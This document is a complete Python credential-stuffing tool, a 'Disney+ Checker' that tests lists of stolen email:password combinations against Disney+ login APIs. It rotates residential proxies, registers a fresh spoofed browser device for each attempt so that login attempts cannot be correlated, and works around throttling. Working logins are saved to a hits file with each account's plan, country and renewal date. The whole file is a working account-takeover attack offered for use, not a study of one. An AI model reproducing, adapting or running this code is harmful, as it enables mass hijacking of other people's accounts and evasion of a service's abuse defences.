#!/usr/bin/env python3
"""
Output:
  EmailVerified = true | Country = TW | Plan = [Disney+ Standard…] | Free Trial = false | Next Renewal Date = 2025-11-02
"""

import os
import sys
import json
import time
import itertools
import urllib.parse
import urllib.request
import urllib.error
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock

from rich.console import Console
from rich.progress import (
    Progress, BarColumn, SpinnerColumn,
    TextColumn, TimeElapsedColumn, MofNCompleteColumn,
)

console = Console(highlight=False)

# ── Constants ─────────────────────────────────────────────────────────────────

_API_KEY = (
    "ZGlzbmV5JmJyb3dzZXImMS4wLjA"
    ".Cu56AgSfBTDag5NiRA81oLHkDZfu5L3CKadnefEAY84"
)
_CLIENT_ID      = "disney-svod-3d9324fc"
_DEVICE_GQL     = "https://disney.api.edge.bamgrid.com/graph/v1/device/graphql"
_PUBLIC_GQL     = "https://disney.api.edge.bamgrid.com/v1/public/graphql"
_TOKEN_URL      = "https://disney.api.edge.bamgrid.com/token"
_IDP_LOGIN      = "https://disney.api.edge.bamgrid.com/idp/login"
_ACCOUNTS_GRANT = "https://disney.api.edge.bamgrid.com/accounts/grant"
_ACCOUNTS_ME    = "https://disney.api.edge.bamgrid.com/accounts/me"
_SUBSCRIBERS    = "https://disney.api.edge.bamgrid.com/v2/subscribers"
_SUBSCRIPTIONS  = "https://disney.api.edge.bamgrid.com/subscriptions"
_DP_HOME        = "https://www.disneyplus.com/login"

_CFG_PATH       = os.path.join(os.path.dirname(__file__), ".disneyplus_cfg.json")
_HITS_PATH      = os.path.join(os.path.dirname(__file__), "hits.txt")

_BAMSDK_VERSION = "35.2"

_BASE_HDRS = {
    "Accept":               "application/json; charset=utf-8",
    "Content-Type":         "application/json; charset=utf-8",
    "X-BAMSDK-Platform-Id": "browser",
    "X-BAMSDK-Client-Id":   _CLIENT_ID,
    "X-BAMSDK-Version":     _BAMSDK_VERSION,
    "X-DSS-Edge-Accept":    "vnd.dss.edge+json; version=2",
    "User-Agent": (
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/124.0.0.0 Safari/537.36"
    ),
    "Origin":   "https://www.disneyplus.com",
    "Referer":  "https://www.disneyplus.com/",
    "Accept-Language": "en-US,en;q=0.9",
}

_THROTTLE_DELAY = 5   # seconds to wait after a throttle before retrying
_MAX_RETRIES    = 3   # max retries on throttle

_REGISTER_MUTATION = """mutation registerDevice($input: RegisterDeviceInput!) {
  registerDevice(registerDevice: $input) {
    grant { grantType assertion }
  }
}"""

_LOGIN_MUTATION = (
    "mutation login($input: LoginInput!) { login(login: $input) { actionGrant } }"
)

_LOGIN_WITH_AG_MUTATION = (
    "mutation loginWithActionGrant($input: LoginWithActionGrantInput!) {"
    " loginWithActionGrant(login: $input) {"
    "   token { accessToken refreshToken }"
    "   activeSession { sessionId }"
    " }"
    "}"
)

_REGISTER_INPUT = {
    "applicationRuntime": "chrome",
    "attributes": {
        "browserName":            "chrome",
        "browserVersion":         "124.0.0.0",
        "manufacturer":           "apple",        # lowercase — matches real browser
        "model":                  None,
        "operatingSystem":        "macintosh",    # matches real browser exactly
        "operatingSystemVersion": "10.15.7",
        "osDeviceIds":            [],
    },
    "deviceFamily":    "browser",
    "deviceLanguage":  "en-US",
    "deviceProfile":   "macosx",
}

# ── Locks / shared state ──────────────────────────────────────────────────────

_hits_lock = Lock()
_proxy_lock = Lock()

# ── Proxy helpers ─────────────────────────────────────────────────────────────

class ProxyRotator:
    def __init__(self, proxies: list):
        self._cycle = itertools.cycle(proxies) if proxies else itertools.cycle([None])

    def next(self):
        with _proxy_lock:
            return next(self._cycle)


def _make_opener(proxy_url):
    if proxy_url:
        ph = urllib.request.ProxyHandler({"http": proxy_url, "https": proxy_url})
        return urllib.request.build_opener(ph)
    return urllib.request.build_opener()


def _mask_proxy(proxy_url):
    if not proxy_url:
        return "direct"
    import re
    return re.sub(r"(://[^:]+):([^@]+)@", r"\1:***@", proxy_url)


def _load_proxy_file(path: str) -> list:
    proxies = []
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    if "://" not in line:
                        line = "http://" + line
                    proxies.append(line)
    except FileNotFoundError:
        console.print(f"  [bold red]✗[/bold red] Proxy file not found: {path}")
    return proxies

# ── Low-level HTTP ────────────────────────────────────────────────────────────

def _gql(opener, url: str, query: str, variables: dict, op: str,
         auth: str, timeout: int = 20):
    payload = json.dumps({"query": query, "variables": variables,
                          "operationName": op}).encode()
    req = urllib.request.Request(
        url, data=payload,
        headers={**_BASE_HDRS, "Authorization": f"Bearer {auth}"})
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        try:
            body = json.loads(e.read() or b"{}")
        except Exception:
            body = {}
        return e.code, body
    except Exception as exc:
        return 0, {"_exc": str(exc)}


def _post_json(opener, url: str, body: dict, auth: str, timeout: int = 20):
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        url, data=data,
        headers={**_BASE_HDRS, "Authorization": f"Bearer {auth}"})
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        try:
            body_j = json.loads(e.read() or b"{}")
        except Exception:
            body_j = {}
        return e.code, body_j
    except Exception as exc:
        return 0, {"_exc": str(exc)}


def _token_form(opener, form: dict, timeout: int = 20):
    data = urllib.parse.urlencode(form).encode()
    req = urllib.request.Request(
        _TOKEN_URL, data=data,
        headers={**_BASE_HDRS,
                 "Content-Type": "application/x-www-form-urlencoded",
                 "Authorization": f"Bearer {_API_KEY}"})
    try:
        with opener.open(req, timeout=timeout) as r:
            return json.loads(r.read())
    except urllib.error.HTTPError as e:
        try:
            body = json.loads(e.read() or b"{}")
        except Exception:
            body = {}
        return {"_error": e.code, **body}
    except Exception as exc:
        return {"_exc": str(exc)}


def _get_json(opener, url: str, auth: str, timeout: int = 20):
    req = urllib.request.Request(
        url, headers={**_BASE_HDRS, "Authorization": f"Bearer {auth}"})
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        try:
            body = json.loads(e.read() or b"{}")
        except Exception:
            body = {}
        return e.code, body
    except Exception as exc:
        return 0, {"_exc": str(exc)}

# ── Device token — fresh per account (avoids fingerprint correlation) ─────────

def _fresh_device_token(opener, timeout: int = 20) -> str:
    """Register a brand-new device and exchange for a device JWE token.
    Each account check gets its own device identity so Disney can't
    correlate multiple login attempts to the same 'device'.
    """
    s, r = _gql(opener, _DEVICE_GQL, _REGISTER_MUTATION,
                {"input": _REGISTER_INPUT}, "registerDevice", _API_KEY, timeout)
    if s != 200 or not (r.get("data") or {}).get("registerDevice"):
        raise RuntimeError(f"registerDevice failed {s}: {r}")
    assertion = r["data"]["registerDevice"]["grant"]["assertion"]

    tok = _token_form(opener, {
        "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
        "latitude": "0", "longitude": "0", "platform": "browser",
        "subject_token": assertion,
        "subject_token_type": "urn:bamtech:params:oauth:token-type:device",
    }, timeout)
    if "access_token" not in tok:
        raise RuntimeError(f"Device token exchange failed: {tok}")
    return tok["access_token"]

# ── Data extraction helpers ───────────────────────────────────────────────────

def _get_country(me: dict) -> str:
    attrs = me.get("attributes", {})

    # 1. Purchase location (most reliable — reflects actual billing country)
    purchase = attrs.get("locations", {}).get("purchase", {})
    if purchase.get("country"):
        return purchase["country"].upper()

    # 2. Consent preference: dss_country_code
    for elem in (attrs.get("consentPreferences") or {}).get("dataElements", []):
        if elem.get("name") == "dss_country_code" and elem.get("value"):
            return elem["value"].upper()

    # 3. Consent preference: ot_country_code
    for elem in (attrs.get("consentPreferences") or {}).get("dataElements", []):
        if elem.get("name") == "ot_country_code" and elem.get("value"):
            return elem["value"].upper()

    # 4. Registration geoip
    reg = attrs.get("locations", {}).get("registration", {})
    geoip = reg.get("geoIp", {})
    if geoip.get("country"):
        return geoip["country"].upper()

    return "N/A"


def _get_active_sub(subscriptions: list) -> dict:
    """Return the first ACTIVE/SUBSCRIBED subscription, else {}."""
    for s in subscriptions:
        state = s.get("state", "")
        if state == "ACTIVE":
            return s
        # /subscriptions endpoint uses status.type
        status = (s.get("status") or {}).get("type", "")
        if status == "SUBSCRIBED" or s.get("isActive"):
            return s
    return {}


def _get_renewal_date(subscriptions_raw: list, v2_subs: list) -> str:
    """Best-effort next renewal date from /subscriptions (legacy endpoint)."""
    # /subscriptions has nextRenewalDate field; prefer active ones
    active_s = [s for s in subscriptions_raw if s.get("isActive")]
    all_s = active_s or subscriptions_raw
    for s in all_s:
        nrd = s.get("nextRenewalDate")
        if nrd:
            return nrd[:10]
    return "N/A"


def _format_hit_line(me: dict, v2: dict, subscriptions_raw: list) -> tuple:
    """Return (has_active_plan: bool, formatted_line: str)."""
    attrs = me.get("attributes", {})
    email_verified = str(attrs.get("emailVerified", False)).lower()
    country = _get_country(me)

    subscriber_status = v2.get("subscriberStatus", "UNKNOWN")
    v2_subs = v2.get("subscriptions", [])

    active = _get_active_sub(v2_subs)
    if active:
        product        = active.get("product", {})
        plan_name      = product.get("name") or "Disney Plus"
        term           = active.get("term", {})
        is_trial       = term.get("isFreeTrial", False)
        free_trial_str = "true" if is_trial else "false"
        has_plan       = True
    else:
        plan_name      = subscriber_status.title()
        free_trial_str = "false"
        has_plan       = False

    renewal = _get_renewal_date(subscriptions_raw, v2_subs)

    line = (
        f"EmailVerified = {email_verified} | "
        f"Country = {country} | "
        f"Plan = [{plan_name}] | "
        f"Free Trial = {free_trial_str} | "
        f"Next Renewal Date = {renewal}"
    )
    return has_plan, line

# ── Core account checker ──────────────────────────────────────────────────────

def _err_code(e: dict) -> str:
    """Extract error code from either REST or GQL error object."""
    return (e.get("code") or e.get("extensions", {}).get("code") or "").lower()


def _is_throttled(errors: list) -> bool:
    return any("throttled" in _err_code(e) for e in errors)


def _is_bad_creds(errors: list, http_status: int) -> bool:
    bad_fragments = ("bad-credentials", "not-found", "user-disabled",
                     "identity.bad-credentials", "invalid-credentials",
                     "identity.not-found")
    for e in errors:
        code = _err_code(e)
        if any(f in code for f in bad_fragments):
            return True
    return http_status == 401


def check_account(
    email: str,
    password: str,
    proxy_url,
    timeout: int = 20,
) -> dict:
    opener = _make_opener(proxy_url)
    result = {"email": email, "password": password, "proxy": proxy_url}

    # ── Steps 1-2: fresh device registration per account ─────────────────────
    try:
        dev_tok = _fresh_device_token(opener, timeout)
    except Exception as exc:
        return {**result, "status": "ERROR", "reason": f"device-token: {exc}"}

    # ── Step 3: obtain id_token via GQL login mutation (less throttle-prone),
    #            fall back to /idp/login if GQL itself gets throttled.
    id_tok = None
    for attempt in range(1, _MAX_RETRIES + 1):
        # --- Primary: GQL public/graphql login mutation ---
        s, r = _gql(opener, _PUBLIC_GQL, _LOGIN_MUTATION,
                    {"input": {"email": email, "password": password}},
                    "login", dev_tok, timeout)

        errors = r.get("errors", [])

        if s == 200 and not errors:
            action_grant = (r.get("data") or {}).get("login", {}).get("actionGrant")
            if action_grant:
                id_tok = action_grant
                break

        if _is_throttled(errors):
            # GQL throttled → try /idp/login as fallback on same attempt
            s2, r2 = _post_json(opener, _IDP_LOGIN,
                                {"email": email, "password": password},
                                dev_tok, timeout)
            errors2 = r2.get("errors", [])
            if s2 == 200 and "id_token" in r2:
                id_tok = r2["id_token"]
                break
            if _is_throttled(errors2):
                if attempt < _MAX_RETRIES:
                    delay = _THROTTLE_DELAY * attempt
                    time.sleep(delay)
                    try:
                        dev_tok = _fresh_device_token(opener, timeout)
                    except Exception:
                        pass
                    continue
                return {**result, "status": "ERROR",
                        "reason": f"throttled after {attempt} attempts"}
            if _is_bad_creds(errors2, s2):
                return {**result, "status": "BAD"}
            desc = (errors2[0].get("description", "") or _err_code(errors2[0])
                    if errors2 else "")
            return {**result, "status": "ERROR",
                    "reason": desc or f"idp/login HTTP {s2}"}

        if _is_bad_creds(errors, s):
            return {**result, "status": "BAD"}

        # any other non-200 / unexpected → error
        desc = (_err_code(errors[0]) if errors else "")
        return {**result, "status": "ERROR",
                "reason": desc or f"gql-login HTTP {s}"}

    if not id_tok:
        return {**result, "status": "ERROR", "reason": "login: no id_token"}

    # ── Step 4: loginWithActionGrant → account JWT (GQL path, preferred) ─────
    #   Falls back to REST /accounts/grant + /token if GQL path fails.
    acc_tok = None
    s, r = _gql(opener, _PUBLIC_GQL, _LOGIN_WITH_AG_MUTATION,
                {"input": {"actionGrant": id_tok}},
                "loginWithActionGrant", dev_tok, timeout)
    errors = r.get("errors", [])
    ag_data = (r.get("data") or {}).get("loginWithActionGrant", {})
    gql_acc_tok = (ag_data.get("token") or {}).get("accessToken")

    if s == 200 and gql_acc_tok:
        acc_tok = gql_acc_tok
    else:
        # Fallback: REST /accounts/grant + /token
        s2, r2 = _post_json(opener, _ACCOUNTS_GRANT,
                            {"id_token": id_tok},
                            dev_tok, timeout)
        if s2 != 200 or "assertion" not in r2:
            errs2 = r2.get("errors", [])
            desc2 = errs2[0].get("description", "") if errs2 else ""
            return {**result, "status": "ERROR",
                    "reason": desc2 or f"accounts/grant HTTP {s2}"}

        acc_assertion = r2["assertion"]
        tok2 = _token_form(opener, {
            "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
            "subject_token": acc_assertion,
            "subject_token_type": "urn:bamtech:params:oauth:token-type:account",
            "latitude": "0", "longitude": "0", "platform": "browser",
        }, timeout)
        acc_tok = tok2.get("access_token")
        if not acc_tok:
            return {**result, "status": "ERROR",
                    "reason": f"account token: {tok2.get('error_description', str(tok2))[:80]}"}

    # ── Step 5: GET /accounts/me ──────────────────────────────────────────────
    s_me, me = _get_json(opener, _ACCOUNTS_ME, acc_tok, timeout)
    if s_me != 200:
        me = {}

    # ── Step 6: GET /v2/subscribers ───────────────────────────────────────────
    s_subs, v2 = _get_json(opener, _SUBSCRIBERS, acc_tok, timeout)
    if s_subs != 200:
        v2 = {"subscriberStatus": "UNKNOWN", "subscriptions": []}

    # ── Step 7: GET /subscriptions (for nextRenewalDate) ──────────────────────
    subscriptions_raw = []
    s_rs, rs = _get_json(opener, _SUBSCRIPTIONS, acc_tok, timeout)
    if s_rs == 200 and isinstance(rs, list):
        subscriptions_raw = rs

    has_plan, hit_line = _format_hit_line(me, v2, subscriptions_raw)
    return {**result, "status": "HIT", "plan": hit_line, "has_plan": has_plan}

# ── Output + save ─────────────────────────────────────────────────────────────

def _print_result(res: dict, verbose: bool = True) -> None:
    status = res.get("status")
    em = res.get("email", "")
    pw = res.get("password", "")
    if status == "HIT":
        plan = res.get("plan", "")
        tag  = "[bold green]HIT[/bold green]" if res.get("has_plan") else "[bold yellow]HIT[/bold yellow]"
        console.print(f"  {tag}  [white]{em}:{pw}[/white]  [dim]→[/dim]  [cyan]{plan}[/cyan]")
    elif status == "BAD":
        if verbose:
            console.print(f"  [bold red]BAD[/bold red]  [dim]{em}:{pw}[/dim]")
    else:
        reason = res.get("reason", "")
        if verbose:
            console.print(
                f"  [bold yellow]ERR[/bold yellow]  "
                f"[dim]{em}:{pw}  ({reason})[/dim]"
            )


def _section_header(title: str, width: int = 50) -> str:
    """Build a ---Title--- style header of a fixed total width."""
    inner = f" {title} "
    dashes = width - len(inner)
    left  = dashes // 2
    right = dashes - left
    return "-" * left + inner + "-" * right


def _print_sections(active_hits: list, no_plan_hits: list) -> None:
    """Print final two-section summary to the screen."""
    console.print()
    console.print(f"[bold yellow]{_section_header('No Plans')}[/bold yellow]")
    if no_plan_hits:
        for i, res in enumerate(no_plan_hits, 1):
            console.print(
                f"[yellow]{i}. {res['email']}:{res['password']} | {res.get('plan', 'N/A')}[/yellow]"
            )
    else:
        console.print("[dim](none)[/dim]")

    console.print()
    console.print(f"[bold green]{_section_header('Active Plans')}[/bold green]")
    if active_hits:
        for i, res in enumerate(active_hits, 1):
            console.print(
                f"[green]{i}. {res['email']}:{res['password']} | {res.get('plan', 'N/A')}[/green]"
            )
    else:
        console.print("[dim](none)[/dim]")
    console.print()


def _write_hits_file(active_hits: list, no_plan_hits: list) -> None:
    """Write hits.txt with the two-section format (overwrites previous run)."""
    if not active_hits and not no_plan_hits:
        return
    with _hits_lock:
        with open(_HITS_PATH, "w", encoding="utf-8") as f:
            f.write(_section_header("No Plans") + "\n")
            if no_plan_hits:
                for i, res in enumerate(no_plan_hits, 1):
                    f.write(f"{i}. {res['email']}:{res['password']} | {res.get('plan', 'N/A')}\n")
            else:
                f.write("(none)\n")
            f.write("\n")
            f.write(_section_header("Active Plans") + "\n")
            if active_hits:
                for i, res in enumerate(active_hits, 1):
                    f.write(f"{i}. {res['email']}:{res['password']} | {res.get('plan', 'N/A')}\n")
            else:
                f.write("(none)\n")

# ── Bulk runner ───────────────────────────────────────────────────────────────

def run_bulk(
    accounts: list,
    rotator: "ProxyRotator",
    workers: int = 5,
    timeout: int = 20,
    check_delay: float = 1.0,
) -> tuple:
    """Run bulk checks.

    check_delay: seconds to sleep between submitting each account to the pool.
    A small stagger (0.5–2 s) greatly reduces per-IP throttling by spreading
    out the login requests instead of firing them all simultaneously.
    """
    hits = bad = errors = 0
    active_hits: list = []
    no_plan_hits: list = []
    total = len(accounts)

    with Progress(
        SpinnerColumn(),
        TextColumn("[bold blue]Checking[/bold blue]"),
        BarColumn(),
        MofNCompleteColumn(),
        TextColumn(
            "[green]{task.fields[hits]}H[/green] "
            "[red]{task.fields[bad]}B[/red] "
            "[yellow]{task.fields[err]}E[/yellow]"
        ),
        TimeElapsedColumn(),
        console=console, transient=False,
    ) as progress:
        task = progress.add_task("checking", total=total, hits=0, bad=0, err=0)

        with ThreadPoolExecutor(max_workers=workers) as pool:
            futures = {}
            for em, pw in accounts:
                fut = pool.submit(check_account, em, pw, rotator.next(), timeout)
                futures[fut] = (em, pw)
                if check_delay > 0:
                    time.sleep(check_delay)

            for fut in as_completed(futures):
                res = fut.result()
                st = res.get("status")
                if st == "HIT":
                    hits += 1
                    if res.get("has_plan"):
                        active_hits.append(res)
                    else:
                        no_plan_hits.append(res)
                elif st == "BAD":
                    bad += 1
                else:
                    errors += 1
                _print_result(res, verbose=(st != "BAD"))
                progress.update(task, advance=1, hits=hits, bad=bad, err=errors)

    _print_sections(active_hits, no_plan_hits)
    _write_hits_file(active_hits, no_plan_hits)
    return hits, bad, errors

# ── Combo parsing ─────────────────────────────────────────────────────────────

def _parse_combo_line(line: str):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    parts = line.split(":", 1)
    if len(parts) != 2:
        return None
    em, pw = parts[0].strip(), parts[1].strip()
    if "@" not in em or not pw:
        return None
    return em, pw


def _load_combos_file(path: str) -> list:
    combos = []
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                c = _parse_combo_line(line)
                if c:
                    combos.append(c)
    except FileNotFoundError:
        console.print(f"  [bold red]✗[/bold red] File not found: {path}")
    return combos

# ── Config ────────────────────────────────────────────────────────────────────

_DEFAULT_CFG = {
    "workers":         5,
    "timeout":         20,
    "check_delay":     1.0,
    "proxy_mode":      "residential",
    "proxy_url":       "",
    "proxy_list_path": "",
}


def load_config() -> dict:
    try:
        with open(_CFG_PATH, "r") as f:
            saved = json.load(f)
        return {**_DEFAULT_CFG, **saved}
    except Exception:
        return dict(_DEFAULT_CFG)


def save_config(cfg: dict) -> None:
    try:
        with open(_CFG_PATH, "w") as f:
            json.dump(cfg, f, indent=2)
    except Exception:
        pass


def _build_rotator(cfg: dict) -> "ProxyRotator":
    mode = cfg.get("proxy_mode", "residential")
    if mode == "direct":
        return ProxyRotator([None])
    if mode == "list":
        path = cfg.get("proxy_list_path", "")
        proxies = _load_proxy_file(path)
        if not proxies:
            console.print("  [yellow]![/yellow] Proxy list empty — falling back to direct")
            return ProxyRotator([None])
        console.print(f"  [cyan]•[/cyan] Loaded [bold]{len(proxies)}[/bold] proxies from list")
        return ProxyRotator(proxies)
    url = cfg.get("proxy_url", "").strip()
    if not url:
        console.print("  [bold red]✗[/bold red] No proxy configured. Set one in Settings → Proxy URL.")
        raise ValueError("proxy_url not set")
    return ProxyRotator([url])

# ── Banner ────────────────────────────────────────────────────────────────────

_BANNER = r"""
[bold cyan]
 ██████╗ ██╗███████╗███╗   ██╗███████╗██╗   ██╗   ██╗
 ██╔══██╗██║██╔════╝████╗  ██║██╔════╝╚██╗ ██╔╝   ██║
 ██║  ██║██║███████╗██╔██╗ ██║█████╗   ╚████╔╝ ████████╗
 ██║  ██║██║╚════██║██║╚██╗██║██╔══╝    ╚██╔╝  ╚══██╔══╝
 ██████╔╝██║███████║██║ ╚████║███████╗   ██║      ██║
 ╚═════╝ ╚═╝╚══════╝╚═╝  ╚═══╝╚══════╝   ╚═╝      ╚═╝
[/bold cyan][dim]                        Disney+ Checker  v3.2[/dim]
[italic dim]                              Krainium[/italic dim]
"""

# ── CLI ───────────────────────────────────────────────────────────────────────

def _banner_stats(cfg: dict) -> None:
    console.print(_BANNER)
    mode = cfg.get("proxy_mode", "residential")
    url  = cfg.get("proxy_url", "").strip()
    if mode == "residential":
        pstr = _mask_proxy(url) if url else "[bold red]not set — go to Settings → Proxy URL[/bold red]"
    elif mode == "list":
        pstr = cfg.get("proxy_list_path") or "[bold red]no file — go to Settings → Proxy list[/bold red]"
    else:
        pstr = "direct (no proxy)"
    console.print(f"  [bold]Proxy[/bold]   : {pstr}")
    console.print(f"  [bold]Workers[/bold] : [cyan]{cfg['workers']}[/cyan]")
    console.print(f"  [bold]Timeout[/bold] : [cyan]{cfg['timeout']}s[/cyan]")
    console.print(f"  [bold]Delay[/bold]   : [cyan]{cfg.get('check_delay', 1.0)}s[/cyan]  "
                  "[dim](stagger between submissions)[/dim]")
    console.print()


def _settings_menu(cfg: dict) -> dict:
    cfg = dict(cfg)
    console.print("\n[bold]Settings[/bold]")
    console.print(f"  1. Workers     [{cfg['workers']}]")
    console.print(f"  2. Timeout     [{cfg['timeout']}s]")
    console.print(f"  3. Proxy mode  [{cfg['proxy_mode']}]  (residential / list / direct)")
    console.print(f"  4. Proxy URL   [{cfg['proxy_url']}]")
    console.print(f"  5. Proxy list  [{cfg['proxy_list_path'] or 'none'}]")
    console.print(f"  6. Check delay [{cfg.get('check_delay', 1.0)}s]  (stagger between submissions)")
    console.print("  0. Back")
    choice = input("\n  Choice > ").strip()
    if choice == "1":
        v = input(f"  Workers [{cfg['workers']}] > ").strip()
        if v.isdigit() and int(v) > 0:
            cfg["workers"] = int(v)
    elif choice == "2":
        v = input(f"  Timeout [{cfg['timeout']}] > ").strip()
        if v.isdigit() and int(v) > 0:
            cfg["timeout"] = int(v)
    elif choice == "3":
        v = input("  Mode (residential/list/direct) > ").strip().lower()
        if v in ("residential", "list", "direct"):
            cfg["proxy_mode"] = v
            if v == "residential" and not cfg.get("proxy_url", "").strip():
                console.print("  [yellow]No proxy URL set. Enter it now:[/yellow]")
                console.print("  Formats accepted:")
                console.print("    [cyan]host:port:user:pass[/cyan]")
                console.print("    [cyan]http://user:pass@host:port[/cyan]")
                raw = input("  Proxy URL > ").strip()
                if raw:
                    if "://" not in raw:
                        parts = raw.split(":")
                        if len(parts) == 4:
                            raw = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
                        else:
                            raw = "http://" + raw
                    cfg["proxy_url"] = raw
                    console.print(f"  [green]Saved:[/green] {_mask_proxy(raw)}")
    elif choice == "4":
        console.print("  Formats accepted:")
        console.print("    [cyan]host:port:user:pass[/cyan]")
        console.print("    [cyan]http://user:pass@host:port[/cyan]")
        raw = input("  Proxy URL > ").strip()
        if raw:
            if "://" not in raw:
                parts = raw.split(":")
                if len(parts) == 4:
                    raw = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
                else:
                    raw = "http://" + raw
            cfg["proxy_url"] = raw
            console.print(f"  [green]Saved:[/green] {_mask_proxy(raw)}")
    elif choice == "5":
        v = input("  Proxy list path > ").strip()
        cfg["proxy_list_path"] = v
    elif choice == "6":
        v = input(f"  Check delay [{cfg.get('check_delay', 1.0)}] > ").strip()
        try:
            fv = float(v)
            if fv >= 0:
                cfg["check_delay"] = fv
        except ValueError:
            pass
    save_config(cfg)
    return cfg


def _ensure_proxy(cfg: dict) -> dict:
    """If no proxy is set, prompt the user to enter one now."""
    mode = cfg.get("proxy_mode", "residential")
    if mode == "direct":
        return cfg
    if mode == "list" and cfg.get("proxy_list_path"):
        return cfg
    if mode == "residential" and cfg.get("proxy_url", "").strip():
        return cfg
    console.print("\n  [bold yellow]No proxy configured.[/bold yellow]")
    console.print("  A residential/rotating proxy is required (datacenter IPs are blocked).")
    console.print("  Format: [cyan]host:port:user:pass[/cyan]  or  [cyan]http://user:pass@host:port[/cyan]\n")
    raw = input("  Enter proxy > ").strip()
    if not raw:
        console.print("  [red]Skipping — no proxy entered.[/red]")
        return cfg
    if "://" not in raw:
        parts = raw.split(":")
        if len(parts) == 4:
            raw = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
        else:
            raw = "http://" + raw
    cfg = {**cfg, "proxy_url": raw, "proxy_mode": "residential"}
    save_config(cfg)
    console.print(f"  [green]Proxy saved:[/green] {_mask_proxy(raw)}\n")
    return cfg


def main() -> None:
    cfg = load_config()

    while True:
        _banner_stats(cfg)
        console.print("  [bold]1.[/bold] Check combo file")
        console.print("  [bold]2.[/bold] Check single account")
        console.print("  [bold]3.[/bold] Settings")
        console.print("  [bold]0.[/bold] Exit\n")

        choice = input("  > ").strip()

        if choice == "0":
            break

        elif choice == "3":
            cfg = _settings_menu(cfg)

        elif choice == "1":
            cfg = _ensure_proxy(cfg)
            path = input("  Combo file path > ").strip()
            if not path:
                path = os.path.join(os.path.dirname(__file__), "combos.txt")
            accounts = _load_combos_file(path)
            if not accounts:
                console.print("  [red]No valid combos found.[/red]")
                continue
            console.print(f"\n  [cyan]Loaded {len(accounts)} combos[/cyan]")
            try:
                rotator = _build_rotator(cfg)
            except ValueError:
                continue
            t0 = time.time()
            hits, bad, errors = run_bulk(
                accounts, rotator,
                workers=cfg["workers"],
                timeout=cfg["timeout"],
                check_delay=cfg.get("check_delay", 1.0))
            elapsed = time.time() - t0
            console.print(
                f"\n  [bold]Done[/bold] in [cyan]{elapsed:.1f}s[/cyan]  "
                f"[green]{hits} hits[/green]  "
                f"[red]{bad} bad[/red]  "
                f"[yellow]{errors} errors[/yellow]"
            )
            if hits:
                console.print(f"  [green]Hits saved to:[/green] {_HITS_PATH}")
            input("\n  Press Enter to continue...")

        elif choice == "2":
            cfg = _ensure_proxy(cfg)
            combo = input("  email:password > ").strip()
            parsed = _parse_combo_line(combo)
            if not parsed:
                console.print("  [red]Invalid format. Use email:password[/red]")
                continue
            em, pw = parsed
            try:
                rotator = _build_rotator(cfg)
            except ValueError:
                continue
            console.print(f"\n  Checking [cyan]{em}[/cyan] …")
            res = check_account(em, pw, rotator.next(), cfg["timeout"])
            _print_result(res, verbose=True)
            if res.get("status") == "HIT":
                active = [res] if res.get("has_plan") else []
                no_plan = [] if res.get("has_plan") else [res]
                _print_sections(active, no_plan)
                _write_hits_file(active, no_plan)
                console.print(f"  [green]Saved to:[/green] {_HITS_PATH}")
            input("\n  Press Enter to continue...")

        else:
            console.print("  [yellow]Unknown option[/yellow]")


if __name__ == "__main__":
    main()
